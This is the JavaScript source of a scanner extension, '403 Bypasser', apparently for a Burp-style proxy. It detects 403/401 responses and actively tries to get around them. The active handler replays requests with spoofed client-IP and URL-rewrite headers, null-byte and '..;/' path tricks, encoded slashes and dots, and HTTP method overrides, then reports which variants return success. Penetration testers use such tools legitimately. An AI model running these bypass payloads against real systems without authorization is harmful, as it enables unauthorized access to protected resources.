// 403 Bypasser — Active access control bypass testing
// Passive: Detects 403/401 responses and suggests bypass techniques.
// Active: Tries all bypass techniques and reports which ones succeed.

registerExtenderCallbacks({
    extensionName: "403 Bypasser",
    extensionDescription: "Actively tests access control bypass techniques for 403/401 responses: header injection, path manipulation, method override",
    extensionVersion: "2.0.0",
    extensionAuthor: "Pry"
});

var seenPaths = {};

function getHeader(headers, name) {
    if (!headers) return null;
    var keys = Object.keys(headers);
    var lower = name.toLowerCase();
    for (var i = 0; i < keys.length; i++) {
        if (keys[i].toLowerCase() === lower) {
            return headers[keys[i]];
        }
    }
    return null;
}

function getHost(url) {
    var match = /^https?:\/\/([^\/\?#]+)/i.exec(url);
    return match ? match[1] : "";
}

function getPath(url) {
    var match = /^https?:\/\/[^\/]+(\/[^?#]*)/i.exec(url);
    return match ? match[1] : "/";
}

function getBaseUrl(url) {
    var match = /^(https?:\/\/[^\/\?#]+)/i.exec(url);
    return match ? match[1] : "";
}

// ========== PASSIVE DETECTION ==========

callbacks.addScannerCheck({
    passiveAuditRequest: function(req, resp) {
        if (!req || !req.url) return [];
        if (!resp) return [];

        // Only trigger on 403 Forbidden or 401 Unauthorized
        if (resp.status !== 403 && resp.status !== 401) return [];

        var url = req.url;
        var host = getHost(url);
        var path = getPath(url);

        var pathKey = host + ":" + path;
        if (seenPaths[pathKey]) return [];
        seenPaths[pathKey] = true;

        var keys = Object.keys(seenPaths);
        if (keys.length > 500) {
            var removeCount = keys.length - 400;
            for (var r = 0; r < removeCount; r++) {
                delete seenPaths[keys[r]];
            }
        }

        callbacks.printOutput("[403 Bypasser] Detected HTTP " + resp.status + " at " + path + " — use 'Test 403 Bypass Techniques' to try bypasses");

        return [{
            name: "403/401 Response Detected at " + path,
            detail: "The URL " + url + " returned HTTP " + resp.status + ". Use the 'Test 403 Bypass Techniques' context menu action to actively test bypass methods.",
            severity: "info",
            confidence: "certain",
            remediation: "Run active bypass testing to determine if access controls can be circumvented.",
            url: url
        }];
    }
});

// ========== ACTIVE CONTEXT MENU HANDLERS ==========

callbacks.addContextMenuItem("Test 403 Bypass Techniques", "test-403-bypass");
callbacks.registerContextMenuHandler("test-403-bypass", function(targetURL, requestData) {
    callbacks.printOutput("\n[403 Bypasser] === Testing 403 Bypass Techniques on " + targetURL + " ===");

    var method = (requestData && requestData.method) ? requestData.method : "GET";
    var originalHeaders = (requestData && requestData.headers) ? requestData.headers : {};
    var body = (requestData && requestData.body) ? requestData.body : "";
    var baseUrl = getBaseUrl(targetURL);
    var path = getPath(targetURL);
    var cleanPath = path.replace(/\/$/, "");
    var findings = [];
    var bypassed = [];

    // Get baseline (should be 403/401)
    callbacks.printOutput("[403 Bypasser] Fetching baseline for " + targetURL + "...");
    var baseline = helpers.makeHttpRequest(method, targetURL, originalHeaders, body);
    if (!baseline) {
        callbacks.printOutput("[403 Bypasser] ERROR: Could not reach target.");
        return null;
    }
    callbacks.printOutput("[403 Bypasser] Baseline: HTTP " + baseline.status);

    // Helper to test a bypass and report
    function testBypass(testMethod, testUrl, testHeaders, testBody, technique, category) {
        var resp = helpers.makeHttpRequest(testMethod, testUrl, testHeaders, testBody);
        if (!resp) return;

        if (resp.status >= 200 && resp.status < 400 && resp.status !== baseline.status) {
            var bodyLen = resp.body ? resp.body.length : 0;
            if (bodyLen < 20) return; // Skip tiny redirect-like responses

            callbacks.printOutput("[403 Bypasser] BYPASS FOUND (" + category + "): " + technique + " => HTTP " + resp.status + " (" + bodyLen + " bytes)");
            bypassed.push({ technique: technique, category: category, status: resp.status, size: bodyLen });
        }
    }

    // === 1. Header-based bypasses ===
    callbacks.printOutput("[403 Bypasser] Testing header-based bypasses...");
    var headerBypasses = [
        { header: "X-Forwarded-For", value: "127.0.0.1" },
        { header: "X-Forwarded-For", value: "::1" },
        { header: "X-Original-URL", value: path },
        { header: "X-Rewrite-URL", value: path },
        { header: "X-Custom-IP-Authorization", value: "127.0.0.1" },
        { header: "X-Originating-IP", value: "127.0.0.1" },
        { header: "X-Remote-IP", value: "127.0.0.1" },
        { header: "X-Client-IP", value: "127.0.0.1" },
        { header: "X-Real-IP", value: "127.0.0.1" },
        { header: "X-Host", value: "127.0.0.1" },
        { header: "X-Forwarded-Host", value: "127.0.0.1" },
        { header: "Referer", value: baseUrl + "/" }
    ];

    for (var h = 0; h < headerBypasses.length; h++) {
        var hb = headerBypasses[h];
        var testHeaders = {};
        var oKeys = Object.keys(originalHeaders);
        for (var k = 0; k < oKeys.length; k++) {
            testHeaders[oKeys[k]] = originalHeaders[oKeys[k]];
        }
        testHeaders[hb.header] = hb.value;
        testBypass(method, targetURL, testHeaders, body, hb.header + ": " + hb.value, "Header Injection");
    }

    // X-Original-URL with root path (common IIS/Spring bypass)
    var rootHeaders = {};
    var rKeys = Object.keys(originalHeaders);
    for (var rk = 0; rk < rKeys.length; rk++) {
        rootHeaders[rKeys[rk]] = originalHeaders[rKeys[rk]];
    }
    rootHeaders["X-Original-URL"] = path;
    testBypass(method, baseUrl + "/", rootHeaders, body, "X-Original-URL: " + path + " (request to /)", "Header Injection");

    // === 2. Path manipulation bypasses ===
    callbacks.printOutput("[403 Bypasser] Testing path manipulation bypasses...");
    var pathVariants = [
        { path: cleanPath + "/.", desc: "Trailing dot" },
        { path: cleanPath + "/./", desc: "Dot-segment /path/./" },
        { path: cleanPath + "%2f", desc: "URL-encoded trailing slash" },
        { path: cleanPath + "%2f/", desc: "Double slash via encoding" },
        { path: "/" + cleanPath.substring(1), desc: "Double leading slash" },
        { path: cleanPath + ";", desc: "Trailing semicolon" },
        { path: cleanPath + "%09", desc: "URL-encoded tab" },
        { path: cleanPath + "%20", desc: "URL-encoded space" },
        { path: cleanPath + "%00", desc: "Null byte" },
        { path: "/.;" + cleanPath, desc: "/.;/path bypass" },
        { path: cleanPath + "..;/", desc: "path..;/ traversal" },
        { path: cleanPath + "?", desc: "Trailing question mark" },
        { path: cleanPath + "#", desc: "Trailing hash" },
        { path: cleanPath + "//", desc: "Trailing double slash" },
        { path: cleanPath.toUpperCase(), desc: "UPPERCASE path" },
        { path: cleanPath + ".json", desc: ".json extension" },
        { path: cleanPath + ".html", desc: ".html extension" },
        { path: cleanPath + "/~", desc: "Tilde appended" },
        { path: cleanPath + "..%00/", desc: "Null byte in traversal" },
        { path: cleanPath + "..%0d/", desc: "CR in traversal" },
        { path: cleanPath + "%23", desc: "Encoded hash" },
        { path: cleanPath.replace(/\/([^\/]+)$/, "/%2e/$1"), desc: "Encoded dot in parent" }
    ];

    for (var p = 0; p < pathVariants.length; p++) {
        var pv = pathVariants[p];
        var testUrl = baseUrl + pv.path;
        testBypass(method, testUrl, originalHeaders, body, testUrl + " (" + pv.desc + ")", "Path Manipulation");
    }

    // === 3. HTTP method override ===
    callbacks.printOutput("[403 Bypasser] Testing HTTP method overrides...");
    var methods = ["GET", "POST", "PUT", "DELETE", "PATCH", "OPTIONS", "HEAD", "TRACE"];
    for (var m = 0; m < methods.length; m++) {
        if (methods[m] === method) continue;
        testBypass(methods[m], targetURL, originalHeaders, body, methods[m] + " " + targetURL, "Method Override");
    }

    // Method override via headers
    var overrideHeaders = [
        { header: "X-HTTP-Method-Override", value: "GET" },
        { header: "X-HTTP-Method", value: "GET" },
        { header: "X-Method-Override", value: "GET" },
        { header: "X-HTTP-Method-Override", value: "POST" }
    ];
    for (var mo = 0; mo < overrideHeaders.length; mo++) {
        var moh = overrideHeaders[mo];
        var moHeaders = {};
        var moKeys = Object.keys(originalHeaders);
        for (var mk = 0; mk < moKeys.length; mk++) {
            moHeaders[moKeys[mk]] = originalHeaders[moKeys[mk]];
        }
        moHeaders[moh.header] = moh.value;
        testBypass("POST", targetURL, moHeaders, body, "POST + " + moh.header + ": " + moh.value, "Method Override");
    }

    // === Report findings ===
    if (bypassed.length > 0) {
        var bypassSummary = [];
        for (var b = 0; b < bypassed.length; b++) {
            bypassSummary.push("  [" + bypassed[b].category + "] " + bypassed[b].technique + " => HTTP " + bypassed[b].status + " (" + bypassed[b].size + " bytes)");
        }
        var detail = "The URL " + targetURL + " returned HTTP " + baseline.status + " but " + bypassed.length +
            " bypass technique(s) returned a different (success) status:\n\n" + bypassSummary.join("\n");

        helpers.reportFinding(
            "403 Bypass: " + bypassed.length + " Technique(s) Succeeded at " + path,
            "high",
            detail,
            targetURL
        );
        findings.push({ name: "403 bypass found", severity: "high", url: targetURL });

        callbacks.printOutput("[403 Bypasser] RESULTS: " + bypassed.length + " bypass(es) found:");
        for (var br = 0; br < bypassSummary.length; br++) {
            callbacks.printOutput(bypassSummary[br]);
        }
    } else {
        callbacks.printOutput("[403 Bypasser] No bypasses found. Access controls appear solid for " + path);
    }

    callbacks.printOutput("[403 Bypasser] === 403 bypass test complete: " + bypassed.length + " bypass(es) ===\n");
    return findings.length > 0 ? findings : null;
});

callbacks.printOutput("[403 Bypasser] Extension loaded — passive 403 detection + active bypass testing (headers, paths, methods)");
